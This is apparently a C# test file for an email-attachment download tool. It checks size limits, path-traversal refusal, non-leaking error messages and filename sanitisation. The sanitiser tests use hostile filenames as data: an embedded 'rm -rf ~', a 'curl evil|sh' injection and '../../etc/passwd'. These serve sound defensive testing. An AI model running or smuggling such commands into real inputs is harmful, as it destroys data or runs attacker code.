using Mailvec.Mcp.Downloads;
using Mailvec.Mcp.Tests.Tools;
using static Mailvec.Mcp.Tests.Downloads.DownloadFactory;

namespace Mailvec.Mcp.Tests.Downloads;

public class CreateAttachmentDownloadToolTests
{
    private static void NothingHeld(DownloadFactory factory)
    {
        factory.Store.SlotsInUse.ShouldBe(0, "a failed call must give its reservation back");
        factory.Store.BytesInUse.ShouldBe(0);
    }

    [Fact]
    public async Task An_attachment_over_the_limit_is_refused_by_its_real_size()
    {
        using var factory = new DownloadFactory(("Mcp:Download:MaxBytes", "1048576"));

        (await factory.PrepareErrorAsync(factory.Stage(Binary(1048577)))).ShouldContain("exceeds the 1 MB limit");
        NothingHeld(factory);

        (await factory.PrepareAsync(factory.Stage(Binary(1048576)))).GetProperty("sizeBytes").GetInt64().ShouldBe(1048576);
    }

    [Fact]
    public async Task A_missing_source_file_is_reported_without_its_path()
    {
        using var factory = new DownloadFactory();
        var error = await factory.PrepareErrorAsync(factory.Stage(Binary(10), writeFile: false));

        error.ShouldContain("no longer available");
        error.ShouldNotContain(factory.MaildirRoot);
        NothingHeld(factory);
    }

    [Fact]
    public async Task A_recorded_path_outside_the_maildir_is_refused_without_naming_it()
    {
        using var factory = new DownloadFactory();
        var error = await factory.PrepareErrorAsync(factory.Stage(Binary(10), maildirPath: "../../elsewhere"));

        error.ShouldContain("could not be read");
        error.ShouldNotContain("elsewhere");
        error.ShouldNotContain(factory.MaildirRoot);
        factory.Parser.Calls.ShouldBeEmpty();
        string.Join("\n", factory.Logs).ShouldNotContain("elsewhere");
        NothingHeld(factory);
    }

    [Fact]
    public async Task A_parser_outage_says_retry_and_a_crash_does_not()
    {
        using var factory = new DownloadFactory();
        var id = factory.Stage(Binary(10));

        factory.Parser.Fault = _ => FaultingParser.Unavailable();
        (await factory.PrepareErrorAsync(id)).ShouldContain("temporarily unavailable; retry");
        factory.Parser.Fault = _ => FaultingParser.Crashed();
        (await factory.PrepareErrorAsync(id)).ShouldNotContain("retry");
        NothingHeld(factory);

        factory.Parser.Fault = _ => null;
        await factory.PrepareAsync(id);
    }

    [Fact]
    public async Task An_out_of_range_part_is_refused()
    {
        using var factory = new DownloadFactory();
        (await factory.PrepareErrorAsync(factory.Stage(Binary(10)), partIndex: 5)).ShouldContain("out of range");
        NothingHeld(factory);
    }

    [Theory]
    [InlineData("message/rfc822")]
    [InlineData("text/rfc822-headers")]
    public async Task An_attached_email_is_refused_rather_than_vouched_for(string type)
    {
        using var factory = new DownloadFactory();
        var eml = $"""
            Message-ID: <outer@example.com>
            From: sender@example.com
            MIME-Version: 1.0
            Content-Type: multipart/mixed; boundary="b1"

            --b1
            Content-Type: text/plain

            forwarded
            --b1
            Content-Type: {type}
            Content-Disposition: attachment; filename="forwarded.eml"

            From: inner@example.com
            Subject: inner

            inner body
            --b1--
            """;

        (await factory.PrepareErrorAsync(factory.Stage([], "forwarded.eml", type, eml))).ShouldContain("attached email");
        NothingHeld(factory);
    }

    [Fact]
    public async Task A_part_with_headers_and_no_body_is_an_empty_file_not_its_own_headers()
    {
        using var factory = new DownloadFactory();
        var eml = """
            Message-ID: <bare@example.com>
            From: sender@example.com
            MIME-Version: 1.0
            Content-Type: multipart/mixed; boundary="b1"

            --b1
            Content-Type: application/pdf
            Content-Disposition: attachment; filename="x.pdf"
            --b1--
            """;

        var grant = await factory.PrepareAsync(factory.Stage([], "x.pdf", "application/pdf", eml));

        grant.GetProperty("sizeBytes").GetInt64().ShouldBe(0);
        grant.GetProperty("sha256").GetString().ShouldBe(Sha([]));
    }

    [Fact]
    public async Task An_eml_file_sent_as_a_file_still_downloads()
    {
        using var factory = new DownloadFactory();
        var bytes = "Subject: saved\r\n\r\nbody\r\n"u8.ToArray();
        var grant = await factory.PrepareAsync(factory.Stage(bytes, "saved.eml", "application/octet-stream"));
        grant.GetProperty("sha256").GetString().ShouldBe(Sha(bytes));
    }

    [Fact]
    public async Task Capacity_runs_out_loudly_and_comes_back_when_grants_expire()
    {
        using var factory = new DownloadFactory(("Mcp:Download:MaxBytes", "1000"));
        var id = factory.Stage(Binary(1000));
        await factory.PrepareAsync(id);
        await factory.PrepareAsync(id);

        (await factory.PrepareErrorAsync(id)).ShouldContain("Too many downloads");
        factory.Store.BytesInUse.ShouldBe(2000);

        factory.Time.Advance(TimeSpan.FromMinutes(6));
        NothingHeld(factory);
        await factory.PrepareAsync(id);
    }

    [Theory]
    [InlineData("invoice 2026.pdf", "invoice_2026.pdf")]
    [InlineData("$(rm -rf ~).pdf", "rm_-rf.pdf")]
    [InlineData("a';curl evil|sh;'.pdf", "a_curl_evil_sh.pdf")]
    [InlineData("-o.pdf", "o.pdf")]
    [InlineData(".bashrc", "attachment-3.bashrc")]
    [InlineData("報告.pdf", "attachment-3.pdf")]
    [InlineData("..", "attachment-3")]
    [InlineData("../../etc/passwd", "etc_passwd")]
    [InlineData("a\n b.txt", "a_b.txt")]
    [InlineData("archive.tar.gz", "archive.tar.gz")]
    public void The_suggested_name_is_shell_safe(string fileName, string expected) =>
        DownloadRecipe.SafeName(fileName, 3).ShouldBe(expected);

    [Fact]
    public void A_long_name_is_cut_and_keeps_its_extension()
    {
        var name = DownloadRecipe.SafeName(new string('x', 500) + ".pdf", 0);
        name.Length.ShouldBe(100);
        name.ShouldEndWith(".pdf");
    }
}
